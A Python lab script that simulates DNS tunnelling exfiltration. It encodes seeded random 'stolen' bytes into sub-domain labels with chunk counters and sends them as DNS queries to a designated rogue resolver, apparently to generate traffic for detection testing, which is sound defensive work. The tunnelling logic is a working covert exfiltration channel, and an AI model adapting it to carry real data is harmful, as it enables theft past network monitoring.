"""DNS tunnelling: 'stolen' data encoded in unique sub-domain labels, sent to a rogue resolver.

  dns_tunnel.py --server IP --duration S --rate QPS --domain D [--encoding hex|b32|b64u]
                [--label-len N] [--bytes-per-query B] [--qtypes TXT|A,AAAA,CNAME,MX|NULL]
                [--total-bytes N] [--seed N]
b64u = iodine-style base64url labels (mixed case, '-' and '_'). --total-bytes > 0 exfiltrates one
seeded 'file' of that size in order (labels carry a chunk counter) and stops when it is sent.
Each query uses a fresh UDP socket (new source port) like typical tunnelling tools. Payload bytes,
query ids and query types come from a seeded RNG (reproducible).
"""

import argparse
import base64
import random
import sys
import time

sys.path.insert(0, "/lab")
from labnet import udp_exchange  # noqa: E402
from labnet import dns_query  # noqa: E402

QTYPES = {"A": 1, "CNAME": 5, "MX": 15, "TXT": 16, "AAAA": 28, "NULL": 10}

p = argparse.ArgumentParser()
p.add_argument("--server", required=True)
p.add_argument("--duration", type=float, required=True)
p.add_argument("--rate", type=float, required=True)
p.add_argument("--domain", required=True)
p.add_argument("--encoding", choices=["hex", "b32", "b64u"], default="hex")
p.add_argument("--label-len", type=int, default=60)
p.add_argument("--bytes-per-query", type=int, default=60)
p.add_argument("--qtypes", default="TXT")
p.add_argument("--total-bytes", type=int, default=0)
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
qtypes = [QTYPES[q.strip().upper()] for q in a.qtypes.split(",")]

deadline = time.time() + a.duration
n = 0
blob = bytes(rng.getrandbits(8) for _ in range(a.total_bytes)) if a.total_bytes > 0 else b""
while time.time() < deadline:
    if a.total_bytes > 0:
        data = blob[n * a.bytes_per_query:(n + 1) * a.bytes_per_query]
        if not data:
            break
    else:
        data = bytes(rng.getrandbits(8) for _ in range(a.bytes_per_query))
    if a.encoding == "hex":
        enc = data.hex()
    elif a.encoding == "b32":
        enc = base64.b32encode(data).decode().rstrip("=").lower()
    else:
        enc = base64.urlsafe_b64encode(data).decode().rstrip("=")
    labels = [enc[i : i + a.label_len] for i in range(0, len(enc), a.label_len)]
    name = ".".join(labels + [f"s{n}", a.domain]) if a.total_bytes <= 0 else ".".join(labels + [f"{n:x}", a.domain])
    udp_exchange(a.server, 53, dns_query(rng.randint(0, 0xFFFF), name, rng.choice(qtypes)), timeout=1.0)
    n += 1
    time.sleep(1.0 / a.rate)
print(f"dns queries sent: {n} ({a.encoding}, label {a.label_len}, {a.qtypes}, {a.domain})")
